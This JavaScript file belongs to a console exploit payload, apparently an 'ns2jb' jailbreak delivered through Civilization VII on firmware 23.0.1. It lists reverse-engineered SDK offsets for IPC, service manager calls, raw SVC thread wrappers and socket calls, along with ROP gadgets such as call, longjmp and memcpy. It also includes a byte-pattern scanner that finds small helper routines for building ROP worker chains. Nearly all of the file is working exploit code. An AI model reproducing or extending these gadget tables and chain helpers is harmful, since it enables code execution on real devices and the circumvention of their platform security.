/*
 * SDK offsets recovered by static analysis. tools/bundle.mjs injects them into
 * the payload, so the exploit code never spells an offset out by hand.
 */

// ----- TLS / IPC internals (discovered via Ghidra + byte search) -----
const IPC_SEND_DISPATCHER = sdk_base + 0x14ba90n; // checks tpidrro_el0, calls svc

// ----- Mount table / FS internals (confirmed by the reference port, same SDK) -----
const F_FindMount = sdk_base + 0xaaf10n; // nn::fs::detail::Find(FileSystemAccessor**, const char*)

/*
 * svcQueryMemory wrapper (svc #6), hardware-verified on fw 23.0.1 by the Civ VII
 * mount census of 2026-12-18. mount.js re-checks its bytes before using it, so a
 * firmware where the offset moved refuses the walk instead of trusting it.
 */

// ----- Service Manager (sm:) -----
const SM_Initialize = sdk_base + 0x14c960n; // InitializeHipcServiceResolution
const SM_GetService = sdk_base + 0x14cab0n; // ConnectToHipcService(out_handle, name)
const SM_Finalize = sdk_base + 0x14c990n; // FinalizeHipcServiceResolution

// ----- Handle management -----
const F_CloseHandle = sdk_base + 0x168be4n; // svc #0x16 wrapper

// ----- nn::socket (UDP log relay) -----
const F_Socket     = sdk_base + 0x14d4c0n; // nn::socket::Socket(int, int, int)
const F_Connect    = sdk_base + 0x14d3c0n; // nn::socket::Connect(int, const sockaddr*, uint)
const F_Send       = sdk_base + 0x14d340n; // nn::socket::Send(int, const void*, size_t, int)
const F_SockClose  = sdk_base + 0x14d510n; // nn::socket::Close(int)

// ----- Threading (nn::os::*), confirmed against the reference port on the same SDK -----
const F_Sleep = sdk_base + 0x137100n; // nn::os::SleepThread(nanoseconds)
const F_Tick = sdk_base + 0x137240n; // nn::os::GetSystemTick -> returns u64 counter
/*
 * Native counter: 31.25 MHz here, while a legacy SDK reports 19.2 MHz. Every microsecond
 * figure the wave gates compare comes from this number, so `calibrateSystemTickFrequency`
 * (time.js) measures it against a known sleep at startup and rewrites this binding.
 */
let SYSTEM_TICK_FREQUENCY_HZ = 31250000;

// ----- ROP frame gadgets (for worker thread execution chains) -----
const GADGET_LOAD_TABLE = sdk_base + 0x4e094n; // loads function table, dispatches call
const GADGET_CALL4 = sdk_base + 0x359b88n; // sets up 4 args from stack, calls function
const GADGET_SAVE_RESULT = sdk_base + 0x19bcc0n; // stores x0 to [addr], returns
const GADGET_LONGJMP = sdk_base + 0x5511b4n; // restores context from frame, starts chain
const GADGET_MEMSET = sdk_base + 0x522af0n; // memset(dst, val, len) - SDK implementation
const GADGET_MEMCPY = sdk_base + 0x5224e0n; // memcpy(dst, src, len) - SDK implementation

/*
 * ----- SDK intrinsics (discovered by pattern scan) -----
 *
 * The worker frames need small leaf helpers (compare, load, store, arithmetic on
 * memory). Their machine-code shapes are mostly stable across the Nintendo SDK, but
 * the offsets move between builds, so findIntrinsics() scans the module text instead
 * of hardcoding the SB4 addresses. Patterns are the exact instruction words from the
 * reference port; every match is a complete function ending in RET. A build may omit
 * an unused helper (Civ VII has no memoryLessThan64 shape), so callers name the
 * intrinsics they need and only those must be present.
 */
const SDK_TEXT_BYTES = 0x602000;
const INTRINSIC_PATTERNS = Object.freeze({
    equal64: [0xeb01001f, 0x1a9f17e0, 0xd65f03c0],
    and32: [0x0a010000, 0xd65f03c0],
    decrement64: [0xd1000400, 0xd65f03c0],
    load64: [0xf9400000, 0xd65f03c0],
    load32: [0xb9400000, 0xd65f03c0],
    store64: [0xf9000001, 0xd65f03c0],
    store32: [0xb9000001, 0xd65f03c0],
    memoryEqualValue64: [0xf9400008, 0xeb01011f, 0x1a9f17e0, 0xd65f03c0],
    memoryEqual64: [0xf9400008, 0xf9400029, 0xeb09011f, 0x1a9f17e0, 0xd65f03c0],
    memoryNonzero64: [0xf9400008, 0xf100011f, 0x1a9f07e0, 0xd65f03c0],
    memoryZero64: [0xf9400008, 0xf100011f, 0x1a9f17e0, 0xd65f03c0],
    memoryNonzero32: [0xb9400008, 0x7100011f, 0x1a9f07e0, 0xd65f03c0],
    memoryZero32: [0xb9400008, 0x7100011f, 0x1a9f17e0, 0xd65f03c0],
    memoryLessThan64: [0xf9400008, 0xf9400029, 0xeb09011f, 0x1a9f27e0, 0xd65f03c0],
    incrementMemory64: [0xf9400008, 0x91000508, 0xf9000008, 0xd65f03c0],
    addMemory64: [0xf9400008, 0x8b010108, 0xf9000008, 0xd65f03c0],
    decrementMemory64: [0xf9400008, 0x8b020029, 0x8b080128, 0xd1000508, 0xf9000008, 0xd65f03c0],
    normalizeStatus: [0x7100001f, 0x1a9f07e0, 0xd65f03c0],
    scaleBool8: [0xd37df020, 0xd65f03c0],
    discardResult64: [0xf9400bf3, 0xa8c27bfd, 0xd65f03c0],
    identityArgument2: [0xaa0203e0, 0xd65f03c0],
    subtract8: [0xd1002000, 0xd65f03c0],
    callX19: [0xd63f0260, 0xa9444ff4, 0xf9401bf5, 0xa9427bfd, 0x910143ff, 0xd65f03c0]
});
/*
 * Pattern addresses measured on the tested build (firmware 23.0.1, Civ VII 1.0.0,
 * probe-vm-intrinsics of 2026-12-23), relative to sdk_base. Resolving from this
 * table avoids a 6 MiB text scan (about five seconds per run). Each entry is
 * verified against its pattern before use: a build whose text moved falls back
 * to the scan instead of calling a wrong address.
 *
 * Every entry is the pattern's first match in the module text, the address the
 * scan would return. store32 has six matches there; 0x4a830 is the first, in the
 * leaf-helper run that also holds store8 at 0x4a820.
 */
const INTRINSIC_OFFSETS = Object.freeze({
    equal64: 0x7ebdc,
    and32: 0x550ddc,
    normalizeStatus: 0x143670,
    scaleBool8: 0x444240,
    memoryEqual64: 0x20ae50,
    memoryEqualValue64: 0x7f18c,
    memoryNonzero64: 0x8a0d0,
    memoryZero64: 0x313e5c,
    memoryNonzero32: 0x31125c,
    memoryZero32: 0x531bc4,
    store64: 0x7f470,
    load64: 0x7f478,
    load32: 0x15210,
    store32: 0x4a830,
    addMemory64: 0x37bd64,
    incrementMemory64: 0x11c9d4,
    decrementMemory64: 0x37bdec,
    decrement64: 0x52d4,
    discardResult64: 0x2e6c,
    identityArgument2: 0x53cdc,
    subtract8: 0x984a4
});
var INTRINSIC_ADDRESSES = null;
var INTRINSIC_RESOLUTION = null;

/*
 * Report of the last findIntrinsics() call, for the verbose log: how many names the
 * cache and the offset table answered, and which ones paid the text scan instead.
 * A build whose table moved pays that scan again, and this line names the culprit.
 */
function intrinsicResolutionReport() {
    return INTRINSIC_RESOLUTION;
}

function matchesIntrinsicAt(base, offset, words) {
    for (let index = 0; index < words.length; index++) {
        const actual = Number(read32(base + BigInt(offset + index * 4))) >>> 0;

        if (actual !== words[index]) {
            return false;
        }
    }

    return true;
}

function scanIntrinsicPatterns(base, length, patterns, readWord) {
    const byFirstWord = new Map();
    const pending = new Set(Object.keys(patterns));
    const found = {};

    for (const [name, words] of Object.entries(patterns)) {
        const first = words[0];
        const bucket = byFirstWord.get(first) || [];

        bucket.push({name, words});
        byFirstWord.set(first, bucket);
    }

    const lastStart = length - 4;

    for (let offset = 0; offset <= lastStart && pending.size; offset += 4) {
        const word = Number(readWord(base + BigInt(offset))) >>> 0;
        const candidates = byFirstWord.get(word);

        if (!candidates) {
            continue;
        }

        for (const candidate of candidates) {
            if (!pending.has(candidate.name) ||
                offset + candidate.words.length * 4 > length) {
                continue;
            }

            let matches = true;

            for (let index = 1; index < candidate.words.length; index++) {
                const expected = candidate.words[index];
                const actual = Number(readWord(base + BigInt(offset + index * 4))) >>> 0;

                if (actual !== expected) {
                    matches = false;
                    break;
                }
            }

            if (matches) {
                found[candidate.name] = base + BigInt(offset);
                pending.delete(candidate.name);

                if (!pending.size) {
                    break;
                }
            }
        }
    }

    return {found, missing: [...pending].sort()};
}

/** Resolve the requested worker intrinsics in the SDK text and cache the addresses. */
function findIntrinsics(required) {
    const names = Array.isArray(required) ? required : Object.keys(INTRINSIC_PATTERNS);
    const known = new Set([...Object.keys(INTRINSIC_PATTERNS), "identity64", "memcpy", "memset"]);
    const pending = {};
    const knownOffsets = {};
    let cached = 0;

    for (const name of names) {
        if (!known.has(name)) {
            throw new Error("SDK intrinsic unknown: " + name);
        }

        if (INTRINSIC_ADDRESSES !== null && (name in INTRINSIC_ADDRESSES)) {
            cached++;
            continue;
        }

        const offset = INTRINSIC_OFFSETS[name];

        if (offset !== undefined && matchesIntrinsicAt(sdk_base, offset, INTRINSIC_PATTERNS[name])) {
            knownOffsets[name] = sdk_base + BigInt(offset);
            continue;
        }

        if (INTRINSIC_PATTERNS[name]) {
            pending[name] = INTRINSIC_PATTERNS[name];
        }
    }

    if (Object.keys(knownOffsets).length) {
        INTRINSIC_ADDRESSES = {...INTRINSIC_ADDRESSES, ...knownOffsets};
    }

    const pendingNames = Object.keys(pending);
    const scannedOffsets = [];
    let scanMs = 0;

    if (pendingNames.length) {
        const scanStartedAt = Date.now();
        const scanned = scanIntrinsicPatterns(sdk_base, SDK_TEXT_BYTES, pending, read32);

        scanMs = Date.now() - scanStartedAt;

        if (scanned.missing.length) {
            throw new Error("SDK intrinsic scan missed: " + scanned.missing.join(", "));
        }

        for (const name of pendingNames) {
            scannedOffsets.push({name: name, offset: Number(scanned.found[name] - sdk_base)});
        }

        INTRINSIC_ADDRESSES = {...INTRINSIC_ADDRESSES, ...scanned.found};
    }

    INTRINSIC_ADDRESSES = {
        ...INTRINSIC_ADDRESSES,
        identity64: SVC_StartThread + 4n,
        memcpy: GADGET_MEMCPY,
        memset: GADGET_MEMSET
    };
    INTRINSIC_RESOLUTION = {
        requested: names.length,
        cached: cached,
        fromTable: Object.keys(knownOffsets).length,
        scanned: scannedOffsets,
        scanMs: scanMs
    };
    return INTRINSIC_ADDRESSES;
}

/*
 * The resident VM builders compute in Number addresses and expect a page-aligned
 * SDK base. Console addresses stay below 2^53, so the BigInt anchor converts
 * exactly; callers pass 0 and absolute code addresses when the anchor is not
 * page-aligned.
 */
function sdkAnchorNumber() {
    return Number(sdk_base);
}

// ----- Synchronization (nn::os::*) -----
const F_WaitForAddress = sdk_base + 0x168d1cn; // WaitForAddress(addr, type, value, timeout_ns)
const F_SignalToAddress = sdk_base + 0x168d24n; // SignalToAddress(addr, type, value, count)

/*
 * SDK entry points the resident field-copy machine calls directly: IPC send,
 * the memset gadget, svcCloseHandle, tick and sleep, and the raw address
 * arbiter pair the worker gates use. The builders subtract residentCode().sdk
 * so the values land at the sdk + offset form their calls expect.
 */
function machineSdkFunctions() {
    return {
        send: IPC_SEND_DISPATCHER,
        memset: GADGET_MEMSET,
        close: F_CloseHandle,
        sleep: F_Sleep,
        tick: F_Tick,
        signalAddress: F_SignalToAddress,
        waitAddress: F_WaitForAddress
    };
}

/*
 * Raw SVC wrappers: bare kernel calls with no nn::os bookkeeping around them.
 * The offsets come from the ns2jb CivSwitch port and were qualified on the same
 * build. Calling svcCreateThread directly is what avoids the
 * nn::os::CreateThread hang.
 */
const SVC_CreateThread = sdk_base + 0x168b2cn; // svc #0x08; x0=&out_handle, x1=entry, x2=arg, x3=stack_top, w4=prio, w5=core
const SVC_StartThread = sdk_base + 0x168b44n; // svc #0x09; w0=handle
const SVC_ExitThread = sdk_base + 0x168b4cn; // svc #0x0A; never returns. NOT svc #0x07 (ExitProcess!)
const SVC_GetThreadPriority = sdk_base + 0x168b5cn; // x0=&out_prio, w1=handle
const SVC_GetThreadCoreMask = sdk_base + 0x168b7cn; // x0=&out_core, x1=&out_mask, w2=handle

/*
 * svcSetThreadCoreMask (svc #0x0F) takes w0=handle, w1=ideal_core and
 * x2=affinity_mask. The payload finds this offset at runtime by scanning near
 * SVC_GetThreadCoreMask.
 */
var SVC_SetThreadCoreMask = 0n;

/*
 * svcSetThreadActivity (svc 0x32) has no recorded offset: the wrapper table moves
 * between builds, so it is located at runtime by the same `svc #imm ; ret` scan that
 * finds SVC_SetThreadCoreMask, and cached here.
 *
 * It takes w0=handle and w1=activity (0 Runnable, 1 Paused). The kernel refuses to
 * pause the calling thread with ResultBusy, which is the whole reason a freeze does
 * not need to know which thread it is running on.
 */
let SVC_SetThreadActivity = 0n;
const SVC_WaitSync = sdk_base + 0x168bf4n; // x0=&out_idx, x1=handles, w2=count, x3=timeout_ns

// ----- nn::os thread manager list (for borrowing priority from live threads) -----
const THREAD_MANAGER_PTR = sdk_base + 0xb22280n; // read64 -> manager; manager+0xF0 = list; +0x1D0 = sentinel
